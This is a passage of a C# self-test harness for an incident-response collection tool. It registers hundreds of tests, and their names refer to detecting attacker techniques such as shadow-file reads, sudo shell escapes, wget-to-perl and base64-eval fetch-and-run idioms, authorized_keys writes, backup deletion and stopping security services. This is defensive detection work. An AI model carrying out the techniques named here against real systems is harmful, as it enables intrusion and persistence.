using RegistryValueKind = Microsoft.Win32.RegistryValueKind;
#if INCLUDE_TESTS
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Globalization;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Net;
using System.Reflection;
using System.Text;
using System.Threading;
using System.Windows.Forms;
using IR_Collect.Analysis;
using IR_Collect.Analysis.Correlation;
using IR_Collect.Analysis.Correlation.Normalizers;
using IR_Collect.Collectors;
using IR_Collect.Utils;

namespace IR_Collect.Tests
{
    /// <summary>Headless self-tests for review builds (-test). Same assembly as production code.</summary>
    public static partial class IRCollectSelfTests
    {
        public static int RunAndWriteResultFile()
        {
            var sb = new StringBuilder();
            int failed = 0;
            // Keep the process token as it started: an enabled SeBackupPrivilege would bypass deny ACEs in later tests.
            Collector.SkipBackupPrivilegeForTest = true;
            failed += RunOne("OfflineHiveCopy", TestOfflineHiveCopy, sb) ? 0 : 1;
            failed += RunOne("WindowsGaps_prefetch_priority", WindowsGaps_prefetch_priority, sb) ? 0 : 1;
            failed += RunOne("WindowsGaps_autorun_commands", WindowsGaps_autorun_commands, sb) ? 0 : 1;
            failed += RunOne("WindowsGaps_security_product_names", WindowsGaps_security_product_names, sb) ? 0 : 1;
            failed += RunOne("WindowsGaps_suspicious_service_first", WindowsGaps_suspicious_service_first, sb) ? 0 : 1;
            failed += RunOne("WindowsGaps_older_event_selection", WindowsGaps_older_event_selection, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_normalizer_parses_english_localized_and_bounds", WindowsNetwork_normalizer_parses_english_localized_and_bounds, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_normalizer_row_limit_boundary", WindowsNetwork_normalizer_row_limit_boundary, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_private_port_rule_positives_and_sideload", WindowsNetwork_private_port_rule_positives_and_sideload, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_empty_pid_row_never_joins_or_escalates", WindowsNetwork_empty_pid_row_never_joins_or_escalates, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_extensionless_process_name_sideload_fallback", WindowsNetwork_extensionless_process_name_sideload_fallback, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_private_port_rule_negatives", WindowsNetwork_private_port_rule_negatives, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_ambiguous_pid_and_evidence_sanitizing", WindowsNetwork_ambiguous_pid_and_evidence_sanitizing, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_uac_case_ignores_network_connections_txt", WindowsNetwork_uac_case_ignores_network_connections_txt, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_ordering_and_decoys", WindowsNetwork_ordering_and_decoys, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_high_tier_uses_line_order_for_path_and_name", WindowsNetwork_high_tier_uses_line_order_for_path_and_name, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_prefetch_path_vs_name_sideload_association", WindowsNetwork_prefetch_path_vs_name_sideload_association, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_extended_prefix_separators", WindowsNetwork_extended_prefix_separators, sb) ? 0 : 1;
            failed += RunOne("WindowsNetwork_drive_path_classification_boundaries", WindowsNetwork_drive_path_classification_boundaries, sb) ? 0 : 1;

            failed += RunOne("Audit_split_arguments_are_joined", Audit_split_arguments_are_joined, sb) ? 0 : 1;
            failed += RunOne("Csv_line_breaks_do_not_start_rows", Csv_line_breaks_do_not_start_rows, sb) ? 0 : 1;
            failed += RunOne("UnixR9_shadow_read", UnixR9_shadow_read, sb) ? 0 : 1;
            failed += RunOne("UnixR9_recon_tools", UnixR9_recon_tools, sb) ? 0 : 1;
            failed += RunOne("UnixR9_sudo_shell_escape", UnixR9_sudo_shell_escape, sb) ? 0 : 1;
            failed += RunOne("UnixR9_preload_and_key_writes", UnixR9_preload_and_key_writes, sb) ? 0 : 1;
            failed += RunOne("UnixR9_unit_background_program", UnixR9_unit_background_program, sb) ? 0 : 1;
            failed += RunOne("UnixR9_dynamic_loader", UnixR9_dynamic_loader, sb) ? 0 : 1;
            failed += RunOne("UnixR9_backup_deletion", UnixR9_backup_deletion, sb) ? 0 : 1;
            failed += RunOne("UnixR9_security_service_stop", UnixR9_security_service_stop, sb) ? 0 : 1;
            failed += RunOne("UnixR9_account_deletion", UnixR9_account_deletion, sb) ? 0 : 1;
            failed += RunOne("UnixR9_hostile_commands_stay_bounded", UnixR9_hostile_commands_stay_bounded, sb) ? 0 : 1;
            failed += RunOne("UnixR8_passwd_keys2_and_index", UnixR8_passwd_keys2_and_index, sb) ? 0 : 1;
            failed += RunOne("UnixR8_interpreter_stdin_modes", UnixR8_interpreter_stdin_modes, sb) ? 0 : 1;
            failed += RunOne("UnixR8_assignment_nested_substitution", UnixR8_assignment_nested_substitution, sb) ? 0 : 1;
            failed += RunOne("UnixR8_temporary_assignment_scope", UnixR8_temporary_assignment_scope, sb) ? 0 : 1;
            failed += RunOne("UnixR8_wrapper_inspection_modes", UnixR8_wrapper_inspection_modes, sb) ? 0 : 1;
            failed += RunOne("UnixR8_fetch_option_arguments", UnixR8_fetch_option_arguments, sb) ? 0 : 1;
            failed += RunOne("UnixR8_first_shell_command_only", UnixR8_first_shell_command_only, sb) ? 0 : 1;
            failed += RunOne("UnixR8_literal_substitution_quotes", UnixR8_literal_substitution_quotes, sb) ? 0 : 1;
            failed += RunOne("UnixR8_passwd_authorized_keys", UnixR8_passwd_authorized_keys, sb) ? 0 : 1;
            failed += RunOne("UnixR8_passwd_bounds_and_validation", UnixR8_passwd_bounds_and_validation, sb) ? 0 : 1;
            failed += RunOne("UnixR8_var_root_launchagent", UnixR8_var_root_launchagent, sb) ? 0 : 1;
            failed += RunOne("UnixR8_scoped_review_regressions", UnixR8_scoped_review_regressions, sb) ? 0 : 1;
            failed += RunOne("UnixR8_passwd_scratch_homes_rejected", UnixR8_passwd_scratch_homes_rejected, sb) ? 0 : 1;
            failed += RunOne("UnixR7_candidate_sort_position", UnixR7_candidate_sort_position, sb) ? 0 : 1;
            failed += RunOne("UnixR7_all_family_summaries_bounded", UnixR7_all_family_summaries_bounded, sb) ? 0 : 1;
            failed += RunOne("UnixR7_c17_matrix", UnixR7_c17_matrix, sb) ? 0 : 1;
            failed += RunOne("UnixR7_c22_matrix", UnixR7_c22_matrix, sb) ? 0 : 1;
            failed += RunOne("UnixR7_command_positions_and_order", UnixR7_command_positions_and_order, sb) ? 0 : 1;
            failed += RunOne("UnixR7_fetch_negatives_and_redos", UnixR7_fetch_negatives_and_redos, sb) ? 0 : 1;
            failed += RunOne("UnixR7_systemd_paths_and_nested_execution", UnixR7_systemd_paths_and_nested_execution, sb) ? 0 : 1;
            failed += RunOne("UnixR7_launchd_and_keys_anchored", UnixR7_launchd_and_keys_anchored, sb) ? 0 : 1;
            failed += RunOne("UnixR7_c14_real_candidate", UnixR7_c14_real_candidate, sb) ? 0 : 1;
            failed += RunOne("UnixR6_rootkit_summary_bounded", UnixR6_rootkit_summary_bounded, sb) ? 0 : 1;
            failed += RunOne("UnixR6_fetch_token_matrix", UnixR6_fetch_token_matrix, sb) ? 0 : 1;
            failed += RunOne("UnixR6_periodic_bashc", UnixR6_periodic_bashc, sb) ? 0 : 1;
            failed += RunOne("UnixR6_periodic_procsub", UnixR6_periodic_procsub, sb) ? 0 : 1;
            failed += RunOne("UnixR6_periodic_dlrun", UnixR6_periodic_dlrun, sb) ? 0 : 1;
            failed += RunOne("UnixR6_periodic_wgetperl", UnixR6_periodic_wgetperl, sb) ? 0 : 1;
            failed += RunOne("UnixR6_periodic_varind", UnixR6_periodic_varind, sb) ? 0 : 1;
            failed += RunOne("UnixR6_periodic_varind2", UnixR6_periodic_varind2, sb) ? 0 : 1;
            failed += RunOne("UnixR6_periodic_evalb64", UnixR6_periodic_evalb64, sb) ? 0 : 1;
            failed += RunOne("UnixR6_periodic_python_fetch", UnixR6_periodic_python_fetch, sb) ? 0 : 1;
            failed += RunOne("UnixR6_periodic_controls", UnixR6_periodic_controls, sb) ? 0 : 1;
            failed += RunOne("UnixR6_periodic_package_negative", UnixR6_periodic_package_negative, sb) ? 0 : 1;
            failed += RunOne("UnixR6_limit_tail_comment", UnixR6_limit_tail_comment, sb) ? 0 : 1;
            failed += RunOne("UnixR6_tab_before_classification", UnixR6_tab_before_classification, sb) ? 0 : 1;
            failed += RunOne("UnixR6_persistence_root_anchoring", UnixR6_persistence_root_anchoring, sb) ? 0 : 1;
            failed += RunOne("UnixR6_download_idiom_matrix", UnixR6_download_idiom_matrix, sb) ? 0 : 1;
            failed += RunOne("UnixR6_periodic_assignment_bounds", UnixR6_periodic_assignment_bounds, sb) ? 0 : 1;
            failed += RunOne("UnixR6_account_uid_and_perl_versions", UnixR6_account_uid_and_perl_versions, sb) ? 0 : 1;
            failed += RunOne("UnixR6_conflict_summary_bounded", UnixR6_conflict_summary_bounded, sb) ? 0 : 1;
            failed += RunOne("UnixR5_periodic_authorized_keys_bounded", UnixR5_periodic_authorized_keys_bounded, sb) ? 0 : 1;
            failed += RunOne("UnixR5_periodic_authorized_keys_shell", UnixR5_periodic_authorized_keys_shell, sb) ? 0 : 1;
            failed += RunOne("UnixR5_periodic_comment_continuation", UnixR5_periodic_comment_continuation, sb) ? 0 : 1;
            failed += RunOne("UnixR5_periodic_control_padding", UnixR5_periodic_control_padding, sb) ? 0 : 1;
            failed += RunOne("UnixR5_periodic_bigpad_coverage", UnixR5_periodic_bigpad_coverage, sb) ? 0 : 1;
            failed += RunOne("UnixR5_periodic_controls", UnixR5_periodic_controls, sb) ? 0 : 1;
            failed += RunOne("UnixR5_pipe_whitespace", UnixR5_pipe_whitespace, sb) ? 0 : 1;
            failed += RunOne("UnixR5_cwd_conflict_preserves_exe_high", UnixR5_cwd_conflict_preserves_exe_high, sb) ? 0 : 1;
            failed += RunOne("UnixR5_exe_conflict_only_gates_exe", UnixR5_exe_conflict_only_gates_exe, sb) ? 0 : 1;
            failed += RunOne("UnixR5_decoys_retain_real_exe", UnixR5_decoys_retain_real_exe, sb) ? 0 : 1;
            failed += RunOne("UnixR5_account_trust_negatives_and_positives", UnixR5_account_trust_negatives_and_positives, sb) ? 0 : 1;
            failed += RunOne("UnixR5_account_real_journal_intake", UnixR5_account_real_journal_intake, sb) ? 0 : 1;
            failed += RunOne("UnixR4_hidden_conflict_preserves_signal", UnixR4_hidden_conflict_preserves_signal, sb) ? 0 : 1;
            failed += RunOne("UnixR4_priority_cap_keeps_late_miner", UnixR4_priority_cap_keeps_late_miner, sb) ? 0 : 1;
            failed += RunOne("UnixR4_forged_nonhidden_and_clean_deleted", UnixR4_forged_nonhidden_and_clean_deleted, sb) ? 0 : 1;
            failed += RunOne("UnixR4_deleted_state_conflicts", UnixR4_deleted_state_conflicts, sb) ? 0 : 1;
            failed += RunOne("UnixR4_planted_ps_real_intake", UnixR4_planted_ps_real_intake, sb) ? 0 : 1;
            failed += RunOne("UnixR4_nested_roots_rejected", UnixR4_nested_roots_rejected, sb) ? 0 : 1;
            failed += RunOne("UnixR4_periodic_prefers_persistence_category", UnixR4_periodic_prefers_persistence_category, sb) ? 0 : 1;
            failed += RunOne("UnixR4_periodic_evasion_variants", UnixR4_periodic_evasion_variants, sb) ? 0 : 1;
            failed += RunOne("UnixR4_periodic_limits_report_incomplete", UnixR4_periodic_limits_report_incomplete, sb) ? 0 : 1;
            failed += RunOne("UnixR4_periodic_attribute_failure_isolated", UnixR4_periodic_attribute_failure_isolated, sb) ? 0 : 1;
            failed += RunOne("UnixR4_log_redirection_literals", UnixR4_log_redirection_literals, sb) ? 0 : 1;
            failed += RunOne("UnixR4_account_transport_and_family", UnixR4_account_transport_and_family, sb) ? 0 : 1;
            failed += RunOne("UnixR4_evidence_trailing_backslash", UnixR4_evidence_trailing_backslash, sb) ? 0 : 1;
            failed += RunOne("UnixR3_planted_process_sources_rejected", UnixR3_planted_process_sources_rejected, sb) ? 0 : 1;
            failed += RunOne("UnixR3_collection_pid_isolation", UnixR3_collection_pid_isolation, sb) ? 0 : 1;
            failed += RunOne("UnixR3_newline_link_conflict_and_clean_deleted", UnixR3_newline_link_conflict_and_clean_deleted, sb) ? 0 : 1;
            failed += RunOne("UnixR3_duplicate_pid_98k_bounded", UnixR3_duplicate_pid_98k_bounded, sb) ? 0 : 1;
            failed += RunOne("UnixR3_total_rows_and_targets_bounded", UnixR3_total_rows_and_targets_bounded, sb) ? 0 : 1;
            failed += RunOne("UnixR3_persistence_details_injection", UnixR3_persistence_details_injection, sb) ? 0 : 1;
            failed += RunOne("UnixR3_periodic_cron_real_intake", UnixR3_periodic_cron_real_intake, sb) ? 0 : 1;
            failed += RunOne("UnixR3_periodic_body_limits", UnixR3_periodic_body_limits, sb) ? 0 : 1;
            failed += RunOne("UnixR3_quoted_redirection_is_literal", UnixR3_quoted_redirection_is_literal, sb) ? 0 : 1;
            failed += RunOne("UnixR3_evidence_text_is_quoted_and_bounded", UnixR3_evidence_text_is_quoted_and_bounded, sb) ? 0 : 1;
            failed += RunOne("UnixR3_journal_account_origin", UnixR3_journal_account_origin, sb) ? 0 : 1;
            failed += RunOne("IsPathUnderRoot_accepts_child", IsPathUnderRoot_accepts_child, sb) ? 0 : 1;
            failed += RunOne("IsPathUnderRoot_rejects_prefix_sibling", IsPathUnderRoot_rejects_prefix_sibling, sb) ? 0 : 1;
            failed += RunOne("ExtractZip_rejects_traversal_only", ExtractZip_rejects_traversal_only, sb) ? 0 : 1;
            failed += RunOne("ExtractZip_accepts_plain_entry", ExtractZip_accepts_plain_entry, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_permissions", PrivateDirectory_permissions, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_collision", PrivateDirectory_collision, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_missing_parent", PrivateDirectory_missing_parent, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_junction", PrivateDirectory_junction, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_unc", PrivateDirectory_unc, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_unknown_flags", PrivateDirectory_unknown_flags, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_verification", PrivateDirectory_verification, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_parent_rules", PrivateDirectory_parent_rules, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_delete", () => CheckSharedFolder(System.Security.AccessControl.FileSystemRights.Delete, false), sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_ancestor", () => CheckSharedFolder(System.Security.AccessControl.FileSystemRights.DeleteSubdirectoriesAndFiles, true), sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_shared", PrivateDirectory_shared, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_nonempty", () => CheckPrivateSwap(false), sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_file", () => CheckPrivateSwap(true), sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_archive", PrivateDirectory_archive, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_analysis", PrivateDirectory_analysis, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_hive", PrivateDirectory_hive, sb) ? 0 : 1;
            failed += RunOne("PrivateDirectory_ese", PrivateDirectory_ese, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_private_dacl", CollectionOutput_private_dacl, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_existing_refused", CollectionOutput_existing_refused, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_no_persistent_acl_reported", CollectionOutput_no_persistent_acl_reported, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_zip_and_hash_private", CollectionOutput_zip_and_hash_private, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_forward_slash_names", CollectionZip_forward_slash_names, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_backslash_zip_still_extracts", CollectionZip_backslash_zip_still_extracts, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_junction_not_followed", CollectionZip_junction_not_followed, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_file_open_for_write_fails", CollectionZip_file_open_for_write_fails, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_rewritten_names_not_read", CollectionZip_rewritten_names_not_read, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_reparse_tag_allow_list", CollectionZip_reparse_tag_allow_list, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_skip_reason_texts", CollectionZip_skip_reason_texts, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_skipped_list_bounded", CollectionZip_skipped_list_bounded, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_unpaired_surrogate_skipped", CollectionZip_unpaired_surrogate_skipped, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_unreadable_placeholder_skipped", CollectionZip_unreadable_placeholder_skipped, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_packaging_warning_status", CollectionZip_packaging_warning_status, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_reserved_list_name", CollectionZip_reserved_list_name, sb) ? 0 : 1;
            failed += RunOne("CollectionZip_list_name_escaping", CollectionZip_list_name_escaping, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_gui_message_repeats_warning", CollectionOutput_gui_message_repeats_warning, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_remote_mismatch_is_warning", CollectionOutput_remote_mismatch_is_warning, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_normal_file_identical", NoFollowCopy_normal_file_identical, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_never_overwrites", NoFollowCopy_never_overwrites, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_size_bound", NoFollowCopy_size_bound, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_refuses_junction", NoFollowCopy_refuses_junction, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_refuses_file_symlink", NoFollowCopy_refuses_file_symlink, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_gap_in_coverage_step", NoFollowCopy_gap_in_coverage_step, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_held_handle_blocks_rename", CollectionOutput_held_handle_blocks_rename, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_elevated_principals", CollectionOutput_elevated_principals, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_inheritance_reaches_grandchildren", CollectionOutput_inheritance_reaches_grandchildren, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_noninheritable_ace_rejected", CollectionOutput_noninheritable_ace_rejected, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_replaceable_parent_status", CollectionOutput_replaceable_parent_status, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_zip_hash_from_handle", CollectionOutput_zip_hash_from_handle, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_keeps_timestamps", NoFollowCopy_keeps_timestamps, sb) ? 0 : 1;
            failed += RunOne("RecentModifications_hash_no_follow", RecentModifications_hash_no_follow, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_step_budget", NoFollowCopy_step_budget, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_sparse_skipped", NoFollowCopy_sparse_skipped, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_hard_link_counted", NoFollowCopy_hard_link_counted, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_shared_write_counted", NoFollowCopy_shared_write_counted, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_changed_during_copy", NoFollowCopy_changed_during_copy, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_info_note_in_coverage", NoFollowCopy_info_note_in_coverage, sb) ? 0 : 1;
            failed += RunOne("BrowserProfiles_capped", BrowserProfiles_capped, sb) ? 0 : 1;
            failed += RunOne("NoDontReparse_fallback_refuses_links", NoDontReparse_fallback_refuses_links, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_junction_in_requested_path", CollectionOutput_junction_in_requested_path, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_dot_folder_behind_junction", CollectionOutput_dot_folder_behind_junction, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_plain_and_short_paths_accepted", CollectionOutput_plain_and_short_paths_accepted, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_rewritten_names_refused", CollectionOutput_rewritten_names_refused, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_cleanup_checks_identity", CollectionOutput_cleanup_checks_identity, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_integrity_level_decides_elevation", CollectionOutput_integrity_level_decides_elevation, sb) ? 0 : 1;
            failed += RunOne("LiveCopyTemp_elevated_principals", LiveCopyTemp_elevated_principals, sb) ? 0 : 1;
            failed += RunOne("LiveWork_next_to_output_when_elevated", LiveWork_next_to_output_when_elevated, sb) ? 0 : 1;
            failed += RunOne("LiveWork_fallback_is_checked_and_held", LiveWork_fallback_is_checked_and_held, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_unlisted_parent_accepted", CollectionOutput_unlisted_parent_accepted, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_loopback_hosts", CollectionOutput_loopback_hosts, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_real_path_comparison", CollectionOutput_real_path_comparison, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_case_only_junction_refused", CollectionOutput_case_only_junction_refused, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_per_user_budget", NoFollowCopy_per_user_budget, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_low_free_space", NoFollowCopy_low_free_space, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_free_space_rechecked_while_streaming", NoFollowCopy_free_space_rechecked_while_streaming, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_retry_rechecks_admission", NoFollowCopy_retry_rechecks_admission, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_write_failure_refunds_reservation", NoFollowCopy_write_failure_refunds_reservation, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_hard_link_copied_in_profile", NoFollowCopy_hard_link_copied_in_profile, sb) ? 0 : 1;
            failed += RunOne("CollectionOutput_publish_name_checks", CollectionOutput_publish_name_checks, sb) ? 0 : 1;
            failed += RunOne("NoFollowCopy_compressed_allocation_ratio", NoFollowCopy_compressed_allocation_ratio, sb) ? 0 : 1;
            failed += RunOne("NoDontReparse_fallback_relative_walk", NoDontReparse_fallback_relative_walk, sb) ? 0 : 1;
            failed += RunOne("ArchiveIntake_zip_maps_windows_invalid_name", ArchiveIntake_zip_maps_windows_invalid_name, sb) ? 0 : 1;
            failed += RunOne("ArchiveIntake_tar_pax_preserves_unicode_path", ArchiveIntake_tar_pax_preserves_unicode_path, sb) ? 0 : 1;
            failed += RunOne("ArchiveIntake_rejects_zip_expansion_bomb_without_partial_output", ArchiveIntake_rejects_zip_expansion_bomb_without_partial_output, sb) ? 0 : 1;
            failed += RunOne("ArchiveIntake_rejects_targz_expansion_bomb_without_partial_output", ArchiveIntake_rejects_targz_expansion_bomb_without_partial_output, sb) ? 0 : 1;
            failed += RunOne("ArchiveIntake_rejects_low_disk_without_partial_output", ArchiveIntake_rejects_low_disk_without_partial_output, sb) ? 0 : 1;
            failed += RunOne("ArchiveIntake_cancellation_leaves_no_partial_output", ArchiveIntake_cancellation_leaves_no_partial_output, sb) ? 0 : 1;
            failed += RunOne("EventLogLabel_strips_suffix_case_insensitive", EventLogLabel_strips_suffix_case_insensitive, sb) ? 0 : 1;
            failed += RunOne("EventLogLabel_keeps_non_suffix_name", EventLogLabel_keeps_non_suffix_name, sb) ? 0 : 1;
            failed += RunOne("CaseManager_GetRelativePath_accepts_child", CaseManager_GetRelativePath_accepts_child, sb) ? 0 : 1;
            failed += RunOne("CaseManager_GetRelativePath_rejects_prefix_sibling", CaseManager_GetRelativePath_rejects_prefix_sibling, sb) ? 0 : 1;
            failed += RunOne("Cli_unknown_arg_exits_nonzero", Cli_unknown_arg_exits_nonzero, sb) ? 0 : 1;
            failed += RunOne("EscapeArgForCmd_quotes_metachars_without_caret_corruption", EscapeArgForCmd_quotes_metachars_without_caret_corruption, sb) ? 0 : 1;
            failed += RunOne("FactStoreLoad_skips_bad_rows_keeps_good", FactStoreLoad_skips_bad_rows_keeps_good, sb) ? 0 : 1;
            failed += RunOne("FactStoreLoad_unsupported_schema_throws", FactStoreLoad_unsupported_schema_throws, sb) ? 0 : 1;
            failed += RunOne("FactStoreLoad_all_unreadable_rows_throws", FactStoreLoad_all_unreadable_rows_throws, sb) ? 0 : 1;
            failed += RunOne("FactTime_ToComparableUtc_aligns_local_and_utc_same_instant", FactTime_ToComparableUtc_aligns_local_and_utc_same_instant, sb) ? 0 : 1;
            failed += RunOne("FactStore_GetByTimeRange_matches_mixed_kind_same_instant", FactStore_GetByTimeRange_matches_mixed_kind_same_instant, sb) ? 0 : 1;
            failed += RunOne("FactStore_AppendFacts_swaps_without_mutating_old_reference", FactStore_AppendFacts_swaps_without_mutating_old_reference, sb) ? 0 : 1;
            failed += RunOne("FactStore_concurrent_append_and_read_no_exception", FactStore_concurrent_append_and_read_no_exception, sb) ? 0 : 1;
            failed += RunOne("SqliteModule_unsigned_or_missing_dll_is_rejected", SqliteModule_unsigned_or_missing_dll_is_rejected, sb) ? 0 : 1;
            failed += RunOne("ConfigAcl_hardening_keeps_file_readable_and_no_throw", ConfigAcl_hardening_keeps_file_readable_and_no_throw, sb) ? 0 : 1;
            failed += RunOne("CsvExport_neutralizes_formula_injection", CsvExport_neutralizes_formula_injection, sb) ? 0 : 1;
            failed += RunOne("AtomicFile_failure_preserves_published_output_and_cleans_staging", AtomicFile_failure_preserves_published_output_and_cleans_staging, sb) ? 0 : 1;
            failed += RunOne("Collector_output_collision_preserves_existing_evidence", Collector_output_collision_preserves_existing_evidence, sb) ? 0 : 1;
            failed += RunOne("EvidenceManifest_rejects_reparse_attributes", EvidenceManifest_rejects_reparse_attributes, sb) ? 0 : 1;
            failed += RunOne("EvidenceManifest_missing_root_is_incomplete", EvidenceManifest_missing_root_is_incomplete, sb) ? 0 : 1;
            failed += RunOne("RunToFile_streams_output_and_cleans_on_failure", RunToFile_streams_output_and_cleans_on_failure, sb) ? 0 : 1;
            failed += RunOne("MemoryRecord_args_governance_note_round_trips", MemoryRecord_args_governance_note_round_trips, sb) ? 0 : 1;
            failed += RunOne("Tree_lnk_structured_metadata", Tree_lnk_structured_metadata, sb) ? 0 : 1;
            failed += RunOne("Lnk_parser_reads_unicode_and_ansi_local_base_path", Lnk_parser_reads_unicode_and_ansi_local_base_path, sb) ? 0 : 1;
            failed += RunOne("JumpList_ole_cfb_reassembles_regular_and_mini_streams", JumpList_ole_cfb_reassembles_regular_and_mini_streams, sb) ? 0 : 1;
            failed += RunOne("JumpList_ole_cfb_malformed_chains_degrade_safely", JumpList_ole_cfb_malformed_chains_degrade_safely, sb) ? 0 : 1;
            failed += RunOne("JumpList_scan_finds_multiple_nonzero_offset_lnks", JumpList_scan_finds_multiple_nonzero_offset_lnks, sb) ? 0 : 1;
            failed += RunOne("JumpList_text_scan_is_bounded", JumpList_text_scan_is_bounded, sb) ? 0 : 1;
            failed += RunOne("JumpList_content_fallback_preserves_destination_types", JumpList_content_fallback_preserves_destination_types, sb) ? 0 : 1;
            failed += RunOne("MftRunList_parses_valid_and_survives_truncation", MftRunList_parses_valid_and_survives_truncation, sb) ? 0 : 1;
            failed += RunOne("MftNormalizer_action_reflects_timestamp_source", MftNormalizer_action_reflects_timestamp_source, sb) ? 0 : 1;
            failed += RunOne("MftFixup_restores_bytes_at_sector_boundaries", MftFixup_restores_bytes_at_sector_boundaries, sb) ? 0 : 1;
            failed += RunOne("MftParser_prefers_win32_long_name_over_dos_short_name", MftParser_prefers_win32_long_name_over_dos_short_name, sb) ? 0 : 1;
            failed += RunOne("MftParser_follows_resident_attribute_list_file_name_extension", MftParser_follows_resident_attribute_list_file_name_extension, sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_corrupt_values", () => CheckOfflineShim("corrupt_values"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_corrupt_subkeys", () => CheckOfflineShim("corrupt_subkeys"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_corrupt_select", () => CheckOfflineShim("corrupt_select"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_isolation", () => CheckOfflineShim("isolation"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_big_endian", () => CheckOfflineShim("big_endian"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_zero", () => CheckOfflineShim("zero"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_thousand", () => CheckOfflineShim("thousand"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_none", () => CheckOfflineShim("none"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_unknown", () => CheckOfflineShim("unknown"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_string", () => CheckOfflineShim("string"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_old_log", () => CheckOfflineShim("old_log"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_old_string", () => CheckOfflineShim("old_string"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_old_missing", () => CheckOfflineShim("old_missing"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_old_key", () => CheckOfflineShim("old_key"), sb) ? 0 : 1;
            failed += RunOne("ShimCache_offline_old_success", () => CheckOfflineShim("old_success"), sb) ? 0 : 1;
